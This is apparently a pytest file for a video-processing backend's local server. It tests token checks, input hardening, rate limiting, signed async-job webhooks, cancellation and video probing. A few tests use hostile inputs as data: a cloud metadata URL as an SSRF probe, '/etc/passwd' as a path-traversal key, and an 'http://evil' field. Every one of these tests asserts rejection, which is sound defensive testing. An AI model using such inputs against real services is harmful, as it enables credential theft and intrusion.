def _assert_401(token: str) -> None:
    with pytest.raises(HTTPException) as exc_info:
        _call_verify_auth_token(token)
    assert exc_info.value.status_code == 401


class TestVerifyAuthTokenConstantTime:
    SECRET = "test-secret"

    @pytest.fixture
    def compare_digest_spy(self, monkeypatch: pytest.MonkeyPatch):
        real = hmac.compare_digest
        spy = MagicMock(side_effect=real)
        monkeypatch.setattr(hmac, "compare_digest", spy)
        return spy

    def test_correct_token_is_accepted_via_compare_digest(self, monkeypatch, compare_digest_spy):
        monkeypatch.setenv("AUTH_TOKEN", self.SECRET)
        _call_verify_auth_token(self.SECRET)  # must not raise
        compare_digest_spy.assert_called()

    def test_wrong_token_is_rejected_via_compare_digest(self, monkeypatch, compare_digest_spy):
        monkeypatch.setenv("AUTH_TOKEN", self.SECRET)
        _assert_401("wrong-token")
        compare_digest_spy.assert_called()

    def test_rejects_any_token_when_auth_token_not_configured(self, monkeypatch):
        monkeypatch.delenv("AUTH_TOKEN", raising=False)
        _assert_401(self.SECRET)
        _assert_401("")

    def test_rejects_empty_token_when_auth_token_is_empty(self, monkeypatch):
        monkeypatch.setenv("AUTH_TOKEN", "")
        _assert_401("")

    def test_non_ascii_token_is_rejected_with_401_not_500(self, monkeypatch):
        monkeypatch.setenv("AUTH_TOKEN", self.SECRET)
        _assert_401("tést-secret")


# ---------------------------------------------------------------------------
# Manual cut input hardening (Phase 3 audit of the POST /process_video v2
# contract) — HTTP-level guard on the local runner. Moved here (out of
# tests/test_manual_cut_input_hardening.py, which runs in the lean `backend`
# CI job) because it imports local_server, which needs torch/torchaudio to
# import at all.
# ---------------------------------------------------------------------------


class TestProcessVideoEndpointRejectsHostileCutsWith422:
    """HTTP-level guard on the local runner: invalid cuts must be a 422 from
    the request contract, never reach the pipeline (no GPU time spent) and
    never be masked as 500 by the endpoint's generic `except Exception`."""

    @pytest.fixture
    def client_and_pipeline(self, monkeypatch):
        monkeypatch.setenv("AUTH_TOKEN", "test-secret")
        with patch.object(local_server.video_processor, "process_video") as process_video, \
                patch.object(local_server.video_processor, "load_model"):
            yield TestClient(local_server.app), process_video

    def _post_raw(self, client, raw_body: str):
        return client.post(
            "/process_video",
            content=raw_body,
            headers={
                "Authorization": "Bearer test-secret",
                "Content-Type": "application/json",
            },
        )

    @pytest.mark.parametrize("literal", ["NaN", "Infinity", "-Infinity"])
    def test_non_finite_end_literal_never_reaches_pipeline(self, client_and_pipeline, literal):
        # Known limitation (reported, not fixed here): the request IS rejected
        # by the contract, but FastAPI's default RequestValidationError handler
        # echoes the offending `input` (a non-finite float) back in the 422
        # body, and Starlette's JSONResponse refuses to serialize NaN/Inf
        # (allow_nan=False) — so the client sees a 500, not a 422. What this
        # test guarantees is the security-relevant part: the request is never
        # accepted (no 2xx) and never reaches the GPU pipeline.
        # The frontend can't trigger this: JSON.stringify(NaN) emits `null`.
        client, process_video = client_and_pipeline
        client = TestClient(client.app, raise_server_exceptions=False)
        raw = (
            '{"s3_key": "' + PROCESS_VIDEO_KEY + '", "job_id": "' + new_job_id("proc") + '", "mode": "manual", '
            '"manual_cuts": [{"start": 0, "end": ' + literal + "}]}"
        )

        response = self._post_raw(client, raw)

        assert response.status_code in (422, 500)
        process_video.assert_not_called()

    def test_oversized_title_returns_422(self, client_and_pipeline):
        client, process_video = client_and_pipeline
        payload = {
            "s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"),
            "mode": "manual",
            "manual_cuts": [{"start": 0, "end": 5, "title": "x" * 201}],
        }

        response = client.post(
            "/process_video",
            json=payload,
            headers={"Authorization": "Bearer test-secret"},
        )

        assert response.status_code == 422
        process_video.assert_not_called()

    def test_more_than_max_cuts_returns_422(self, client_and_pipeline):
        client, process_video = client_and_pipeline
        payload = {
            "s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"),
            "mode": "manual",
            "manual_cuts": [
                {"start": 0, "end": 5} for _ in range(schemas.MAX_MANUAL_CUTS + 1)
            ],
        }

        response = client.post(
            "/process_video",
            json=payload,
            headers={"Authorization": "Bearer test-secret"},
        )

        assert response.status_code == 422
        process_video.assert_not_called()


# ---------------------------------------------------------------------------
# RNF-RL-03 — per-IP throttling on the local runner. Same shared limiter
# (core/rate_limit.py) and same defaults as main.py; here it is a real
# FastAPI app, so the limiter runs as a route-level dependency, before the
# Bearer check. Single process => the counters really are shared by every
# request this server receives (unlike Modal, where they are per container).
# ---------------------------------------------------------------------------

from core.rate_limit import SlidingWindowRateLimiter  # noqa: E402

RATE_LIMIT_PEER = ("203.0.113.10", 40000)
RATE_LIMIT_OTHER_PEER = ("198.51.100.20", 40000)


@pytest.fixture
def rate_limited_local(monkeypatch):
    monkeypatch.setenv("AUTH_TOKEN", "test-secret")
    monkeypatch.setattr(local_server, "models_loaded", True)
    process = MagicMock(return_value=schemas.ProcessVideoResponse(file_id="x", clips=[]))
    monkeypatch.setattr(local_server.video_processor, "process_video", process)
    downloader = MagicMock(
        return_value={"s3_key": LOCAL_VALID_KEY, "title": "t", "duration": 1, "thumbnail": None}
    )
    monkeypatch.setattr(local_server, "download_youtube_to_s3", downloader)
    monkeypatch.setattr(local_server, "create_object_storage", MagicMock(return_value=FakeObjectStorage()))
    monkeypatch.setattr(
        local_server, "PROCESS_VIDEO_RATE_LIMITER", SlidingWindowRateLimiter(limit=2, window_seconds=60)
    )
    monkeypatch.setattr(
        local_server, "DOWNLOAD_YOUTUBE_RATE_LIMITER", SlidingWindowRateLimiter(limit=3, window_seconds=60)
    )
    return process, downloader


def _rate_limit_payload():
    payload = load_manual_cuts_payload()
    payload["job_id"] = new_job_id("proc")
    return payload


class TestLocalServerRateLimit:
    def test_production_defaults_match_main(self):
        assert local_server.PROCESS_VIDEO_RATE_LIMITER.limit == 10
        assert local_server.DOWNLOAD_YOUTUBE_RATE_LIMITER.limit == 30
        assert local_server.PROCESS_VIDEO_RATE_LIMITER.window_seconds == 60
        assert local_server.DOWNLOAD_YOUTUBE_RATE_LIMITER.window_seconds == 60

    def test_process_video_under_limit_ok_then_429(self, rate_limited_local):
        process, _ = rate_limited_local
        peer = TestClient(app, client=RATE_LIMIT_PEER)
        codes = [
            peer.post("/process_video", json=_rate_limit_payload(), headers=AUTH_HEADERS).status_code
            for _ in range(3)
        ]
        assert codes == [202, 202, 429]
        assert process.call_count == 2

    def test_process_video_429_carries_retry_after(self, rate_limited_local):
        peer = TestClient(app, client=RATE_LIMIT_PEER)
        for _ in range(2):
            peer.post("/process_video", json=_rate_limit_payload(), headers=AUTH_HEADERS)
        response = peer.post("/process_video", json=_rate_limit_payload(), headers=AUTH_HEADERS)
        assert response.status_code == 429
        assert int(response.headers["Retry-After"]) >= 1

    def test_download_youtube_under_limit_ok_then_429(self, rate_limited_local):
        _, downloader = rate_limited_local
        peer = TestClient(app, client=RATE_LIMIT_PEER)
        codes = [
            peer.post("/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS).status_code
            for _ in range(4)
        ]
        assert codes == [202, 202, 202, 429]
        assert downloader.call_count == 3

    def test_other_ip_keeps_its_own_budget(self, rate_limited_local):
        attacker = TestClient(app, client=RATE_LIMIT_PEER)
        for _ in range(4):
            attacker.post("/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS)
        other = TestClient(app, client=RATE_LIMIT_OTHER_PEER)
        response = other.post("/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS)
        assert response.status_code == 202

    def test_unauthenticated_flood_is_throttled_before_auth(self, rate_limited_local):
        """Route-level dependency runs before the Bearer check: token guessing
        (and header-less floods) get 429 after the budget, like main.py."""
        peer = TestClient(app, client=RATE_LIMIT_PEER)
        codes = [
            peer.post(
                "/download_youtube",
                json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")},
                headers={"Authorization": "Bearer wrong-token"},
            ).status_code
            for _ in range(4)
        ]
        assert codes == [401, 401, 401, 429]

    def test_health_check_is_not_throttled(self, rate_limited_local):
        peer = TestClient(app, client=RATE_LIMIT_PEER)
        assert all(peer.get("/").status_code == 200 for _ in range(50))


# ---------------------------------------------------------------------------
# Async jobs (spec docs/historico/superpowers/specs/2026-10-17-backend-jobs-
# assincronos-webhook-spec.md). Real background worker + real HTTP callback
# receiver: /process_video and /download_youtube answer 202 right away, the
# job runs on the single local worker and the result arrives signed at
# BACKEND_WEBHOOK_URL.
# ---------------------------------------------------------------------------

import http.server  # noqa: E402
import threading  # noqa: E402
import time as _time  # noqa: E402

from core import backend_jobs  # noqa: E402

WEBHOOK_SECRET = "local-webhook-secret-0123456789abcdef"


class _CallbackReceiver:
    def __init__(self):
        self.received = []
        self.event = threading.Event()
        receiver = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self):  # noqa: N802
                length = int(self.headers.get("Content-Length", "0"))
                body = self.rfile.read(length)
                receiver.received.append({"headers": dict(self.headers), "body": body})
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"ok":true}')
                receiver.event.set()

            def log_message(self, *args):
                pass

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.server.server_address[1]}/api/webhooks/backend-jobs"
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def wait(self, count=1, timeout=10):
        deadline = _time.monotonic() + timeout
        while len(self.received) < count and _time.monotonic() < deadline:
            _time.sleep(0.02)
        assert len(self.received) >= count, f"expected {count} callbacks, got {len(self.received)}"
        return self.received

    def close(self):
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture
def real_async_jobs(monkeypatch):
    receiver = _CallbackReceiver()
    monkeypatch.setenv("AUTH_TOKEN", "test-secret")
    monkeypatch.setenv("BACKEND_WEBHOOK_URL", receiver.url)
    monkeypatch.setenv("BACKEND_WEBHOOK_SECRET", WEBHOOK_SECRET)
    monkeypatch.setattr(local_server, "JOB_REGISTRY", backend_jobs.InMemoryJobRegistry())
    monkeypatch.setattr(local_server, "JOB_EXECUTOR", backend_jobs.BackgroundJobExecutor())
    monkeypatch.setattr(local_server, "CPU_JOB_EXECUTOR", backend_jobs.BackgroundJobExecutor())
    monkeypatch.setattr(local_server, "make_callback_sender", local_server.default_callback_sender)
    monkeypatch.setattr(local_server, "models_loaded", True)
    monkeypatch.setattr(local_server, "create_object_storage", MagicMock(return_value=FakeObjectStorage()))
    yield receiver
    receiver.close()


def _decode_signed(callback):
    header = callback["headers"].get(backend_jobs.SIGNATURE_HEADER)
    assert header, "callback must carry X-Backend-Signature"
    assert backend_jobs.verify_signature(callback["body"], header, WEBHOOK_SECRET, now=int(_time.time()))
    return json.loads(callback["body"])


class TestLocalAsyncJobs:
    def test_process_video_answers_202_before_the_job_finishes(self, real_async_jobs, monkeypatch):
        release = threading.Event()
        started = threading.Event()

        def slow_process(request):
            started.set()
            assert release.wait(10)
            return schemas.ProcessVideoResponse(file_id=request.s3_key, clips=[{"title": "A"}])

        monkeypatch.setattr(local_server.video_processor, "process_video", slow_process)
        payload = {"s3_key": PROCESS_VIDEO_KEY, "preset": "HORMOZI", "job_id": "proc_local_0001"}

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        assert response.json() == {"job_id": "proc_local_0001", "status": "accepted"}
        assert started.wait(5)
        assert real_async_jobs.received == []  # still running: nothing reported yet
        release.set()
        callback = _decode_signed(real_async_jobs.wait()[0])
        assert callback == {
            "job_id": "proc_local_0001",
            "job_type": "process_video",
            "status": "succeeded",
            "result": {"success": True, "file_id": PROCESS_VIDEO_KEY, "clips": [{"title": "A"}]},
            "error": None,
        }

    def test_same_job_id_runs_once(self, real_async_jobs, monkeypatch):
        process = MagicMock(return_value=schemas.ProcessVideoResponse(file_id="x", clips=[]))
        monkeypatch.setattr(local_server.video_processor, "process_video", process)
        payload = {"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_0002"}

        first = client.post("/process_video", json=payload, headers=AUTH_HEADERS)
        second = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert (first.status_code, second.status_code) == (202, 202)
        assert second.json()["status"] == "already_accepted"
        real_async_jobs.wait()
        _time.sleep(0.2)
        assert process.call_count == 1
        assert len(real_async_jobs.received) == 1

    def test_pipeline_manual_cut_error_is_reported_as_failed_422(self, real_async_jobs, monkeypatch):
        monkeypatch.setattr(
            local_server.video_processor,
            "process_video",
            MagicMock(side_effect=local_server.ManualCutExceedsVideoDurationError("cut ends at 20s")),
        )
        response = client.post(
            "/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_0003"}, headers=AUTH_HEADERS
        )
        assert response.status_code == 202
        callback = _decode_signed(real_async_jobs.wait()[0])
        assert callback["status"] == "failed"
        assert callback["result"] is None
        assert callback["error"] == {"status_code": 422, "detail": "cut ends at 20s"}

    def test_unexpected_pipeline_error_is_reported_as_failed_500(self, real_async_jobs, monkeypatch):
        monkeypatch.setattr(
            local_server.video_processor,
            "process_video",
            MagicMock(side_effect=RuntimeError("gpu oom at /home/secret token=abc")),
        )
        client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_0004"}, headers=AUTH_HEADERS)
        raw = real_async_jobs.wait()[0]
        callback = _decode_signed(raw)
        # Adendo 1 (M2): generic 500 with the job ref; the exception stays in the log.
        assert callback["error"] == {
            "status_code": 500,
            "detail": "Erro interno no processamento (ref: proc_local_0004)",
        }
        assert b"secret" not in raw["body"] and b"gpu oom" not in raw["body"]

    def test_download_success_is_reported_with_todays_response(self, real_async_jobs, monkeypatch):
        monkeypatch.setattr(
            local_server,
            "download_youtube_to_s3",
            MagicMock(return_value={"s3_key": LOCAL_VALID_KEY, "title": "P", "duration": 212, "thumbnail": None}),
        )
        response = client.post(
            "/download_youtube",
            json={"url": LOCAL_VALID_URL, "s3_key": LOCAL_VALID_KEY, "job_id": "dl_local_0001"},
            headers=AUTH_HEADERS,
        )
        assert response.status_code == 202
        callback = _decode_signed(real_async_jobs.wait()[0])
        assert callback["job_type"] == "download_youtube"
        assert callback["result"] == {
            "success": True,
            "s3_key": LOCAL_VALID_KEY,
            "title": "P",
            "duration": 212,
            "thumbnail": None,
            "remapped_ranges": None,
            "remapped_cuts": None,
        }

    def test_download_unavailable_is_reported_as_failed_404(self, real_async_jobs, monkeypatch):
        from core.youtube_downloader import YouTubeVideoUnavailableError

        monkeypatch.setattr(
            local_server, "download_youtube_to_s3", MagicMock(side_effect=YouTubeVideoUnavailableError("gone"))
        )
        client.post(
            "/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": "dl_local_0002"}, headers=AUTH_HEADERS
        )
        callback = _decode_signed(real_async_jobs.wait()[0])
        assert callback["error"] == {"status_code": 404, "detail": "YouTube video unavailable: gone"}

    def test_invalid_host_is_sync_400_and_never_reported(self, real_async_jobs):
        response = client.post(
            "/download_youtube",
            json={"url": "http://169.254.169.254/latest/meta-data/", "job_id": "dl_local_0003"},
            headers=AUTH_HEADERS,
        )
        assert response.status_code == 400
        _time.sleep(0.2)
        assert real_async_jobs.received == []

    def test_missing_job_id_is_422(self, real_async_jobs):
        response = client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY}, headers=AUTH_HEADERS)
        assert response.status_code == 422

    def test_missing_webhook_config_is_sync_500(self, real_async_jobs, monkeypatch):
        monkeypatch.delenv("BACKEND_WEBHOOK_URL")
        process = MagicMock()
        monkeypatch.setattr(local_server.video_processor, "process_video", process)
        response = client.post(
            "/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_0005"}, headers=AUTH_HEADERS
        )
        assert response.status_code == 500
        assert "BACKEND_WEBHOOK" not in response.text
        process.assert_not_called()

    # --- Adendo 1 (M1): /cancel_job ---------------------------------------

    def _blocking_process(self, monkeypatch):
        started = {}
        release = threading.Event()
        calls = []

        def process(request):
            calls.append(request.s3_key)
            started.setdefault(len(calls), threading.Event()).set()
            assert release.wait(10)
            return schemas.ProcessVideoResponse(file_id=request.s3_key, clips=[])

        monkeypatch.setattr(local_server.video_processor, "process_video", process)
        return started, release, calls

    def test_cancel_job_still_queued_is_dropped_without_callback(self, real_async_jobs, monkeypatch):
        started, release, calls = self._blocking_process(monkeypatch)
        client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_q001"}, headers=AUTH_HEADERS)
        deadline = _time.monotonic() + 5
        while not calls and _time.monotonic() < deadline:
            _time.sleep(0.02)
        client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_q002"}, headers=AUTH_HEADERS)

        response = client.post("/cancel_job", json={"job_id": "proc_local_q002"}, headers=AUTH_HEADERS)

        assert response.status_code == 202
        assert response.json() == {"job_id": "proc_local_q002", "status": "cancel_requested"}
        release.set()
        callbacks = real_async_jobs.wait(1)
        _time.sleep(0.3)
        assert [json.loads(c["body"])["job_id"] for c in real_async_jobs.received] == ["proc_local_q001"]
        assert len(calls) == 1
        assert callbacks

    def test_cancel_running_job_sends_no_callback(self, real_async_jobs, monkeypatch):
        started, release, calls = self._blocking_process(monkeypatch)
        client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_local_r001"}, headers=AUTH_HEADERS)
        deadline = _time.monotonic() + 5
        while not calls and _time.monotonic() < deadline:
            _time.sleep(0.02)
        assert calls, "job should be running"

        response = client.post("/cancel_job", json={"job_id": "proc_local_r001"}, headers=AUTH_HEADERS)

        assert response.status_code == 202
        release.set()
        _time.sleep(0.5)
        assert real_async_jobs.received == []

    def test_cancel_unknown_job_is_202_and_idempotent(self, real_async_jobs):
        for _ in range(2):
            response = client.post("/cancel_job", json={"job_id": "proc_local_none1"}, headers=AUTH_HEADERS)
            assert response.status_code == 202
            assert response.json()["status"] == "cancel_requested"

    def test_cancel_requires_auth(self, real_async_jobs):
        response = client.post(
            "/cancel_job", json={"job_id": "proc_local_0001"}, headers={"Authorization": "Bearer wrong"}
        )
        assert response.status_code == 401

    @pytest.mark.parametrize("body", [{"job_id": "bad id!"}, {"job_id": "proc_local_0001", "x": 1}, {}])
    def test_cancel_invalid_body_is_422(self, real_async_jobs, body):
        assert client.post("/cancel_job", json=body, headers=AUTH_HEADERS).status_code == 422


# ---------------------------------------------------------------------------
# /probe_video (spec 2026-10-18, upload direto): measures the real duration of
# an uploaded video with ffprobe through a presigned GET URL, async like the
# other jobs. Real ffprobe on tiny ffmpeg-generated files; the presigned URL is
# a local path served by FakeObjectStorage.
# ---------------------------------------------------------------------------

from tests.video_fixtures import make_garbage, make_video  # noqa: E402

PROBE_UPLOAD_KEY = "uploads/user_2abcXYZ/3f2b8c1e-9a4d-4e6b-8f1a-2c3d4e5f6a7b/meu_podcast.mp4"


@pytest.fixture
def probe_storage(monkeypatch, tmp_path):
    monkeypatch.setenv("AUTH_TOKEN", "test-secret")
    storage = FakeObjectStorage(files={PROBE_UPLOAD_KEY: make_video(tmp_path / "v.mp4", seconds=2.0).read_bytes()})
    monkeypatch.setattr(local_server, "create_object_storage", MagicMock(return_value=storage))
    return storage


class TestLocalProbeVideo:
    def test_accepts_202_and_reports_the_measured_duration(self, probe_storage):
        response = client.post(
            "/probe_video", json={"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0001"}, headers=AUTH_HEADERS
        )

        assert response.status_code == 202
        assert response.json() == {"job_id": "probe_local_0001", "status": "accepted"}
        assert CALLBACKS.last["job_type"] == "probe_video"
        result = CALLBACKS.last_result()
        assert 1.8 <= result["duration"] <= 2.2
        assert result["has_video"] is True and result["has_audio"] is True
        assert (result["width"], result["height"]) == (64, 48)

    def test_invalid_file_is_reported_as_failed_422(self, probe_storage, tmp_path):
        probe_storage.files[PROBE_UPLOAD_KEY] = make_garbage(tmp_path / "g.bin").read_bytes()

        client.post("/probe_video", json={"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0002"}, headers=AUTH_HEADERS)

        assert CALLBACKS.last_error() == {"status_code": 422, "detail": "O arquivo enviado não é um vídeo válido."}

    def test_same_job_id_runs_once(self, probe_storage):
        payload = {"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0003"}
        first = client.post("/probe_video", json=payload, headers=AUTH_HEADERS)
        second = client.post("/probe_video", json=payload, headers=AUTH_HEADERS)

        assert (first.status_code, second.status_code) == (202, 202)
        assert second.json()["status"] == "already_accepted"
        assert len(CALLBACKS.sent) == 1

    def test_requires_auth(self, probe_storage):
        response = client.post(
            "/probe_video",
            json={"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0004"},
            headers={"Authorization": "Bearer wrong"},
        )
        assert response.status_code == 401
        assert CALLBACKS.sent == []

    @pytest.mark.parametrize(
        "body",
        [
            {"s3_key": LOCAL_VALID_KEY, "job_id": "probe_local_0005"},  # YouTube key: not an upload
            {"s3_key": "/etc/passwd", "job_id": "probe_local_0006"},
            {"s3_key": PROBE_UPLOAD_KEY},
            {"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0007", "url": "http://evil"},
        ],
    )
    def test_invalid_body_is_422_before_any_job(self, probe_storage, body):
        assert client.post("/probe_video", json=body, headers=AUTH_HEADERS).status_code == 422
        assert CALLBACKS.sent == []

    def test_is_rate_limited(self, probe_storage, monkeypatch):
        from core.rate_limit import SlidingWindowRateLimiter

        monkeypatch.setattr(local_server, "PROBE_VIDEO_RATE_LIMITER", SlidingWindowRateLimiter(limit=1, window_seconds=60))
        payload = {"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_local_0008"}
        assert client.post("/probe_video", json=payload, headers=AUTH_HEADERS).status_code == 202
        assert client.post("/probe_video", json=payload, headers=AUTH_HEADERS).status_code == 429


class TestLocalCpuQueue:
    """Spec 2026-10-18, item 2: download/probe (CPU) must not wait behind a
    multi-minute GPU job. Real background executors + real HTTP callbacks."""

    def test_probe_finishes_while_a_gpu_job_is_still_running(self, real_async_jobs, monkeypatch, tmp_path):
        release = threading.Event()
        started = threading.Event()

        def blocking_process(request):
            started.set()
            assert release.wait(10)
            return schemas.ProcessVideoResponse(file_id=request.s3_key, clips=[])

        monkeypatch.setattr(local_server.video_processor, "process_video", blocking_process)
        storage = FakeObjectStorage(files={PROBE_UPLOAD_KEY: make_video(tmp_path / "v.mp4").read_bytes()})
        monkeypatch.setattr(local_server, "create_object_storage", MagicMock(return_value=storage))

        client.post("/process_video", json={"s3_key": PROCESS_VIDEO_KEY, "job_id": "proc_cpuq_0001"}, headers=AUTH_HEADERS)
        assert started.wait(5)
        client.post("/probe_video", json={"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_cpuq_0001"}, headers=AUTH_HEADERS)

        try:
            first = _decode_signed(real_async_jobs.wait(1)[0])
            assert first["job_id"] == "probe_cpuq_0001"  # GPU job still blocked
            assert first["status"] == "succeeded"
        finally:
            release.set()
        assert {_decode_signed(c)["job_id"] for c in real_async_jobs.wait(2)} == {"proc_cpuq_0001", "probe_cpuq_0001"}

    def test_download_and_probe_use_the_cpu_executor(self, monkeypatch, probe_storage):
        gpu, cpu = MagicMock(wraps=InlineJobExecutor()), MagicMock(wraps=InlineJobExecutor())
        monkeypatch.setattr(local_server, "JOB_EXECUTOR", gpu)
        monkeypatch.setattr(local_server, "CPU_JOB_EXECUTOR", cpu)

        client.post("/probe_video", json={"s3_key": PROBE_UPLOAD_KEY, "job_id": "probe_cpuq_0002"}, headers=AUTH_HEADERS)

        assert cpu.submit.call_count == 1
        assert gpu.submit.call_count == 0
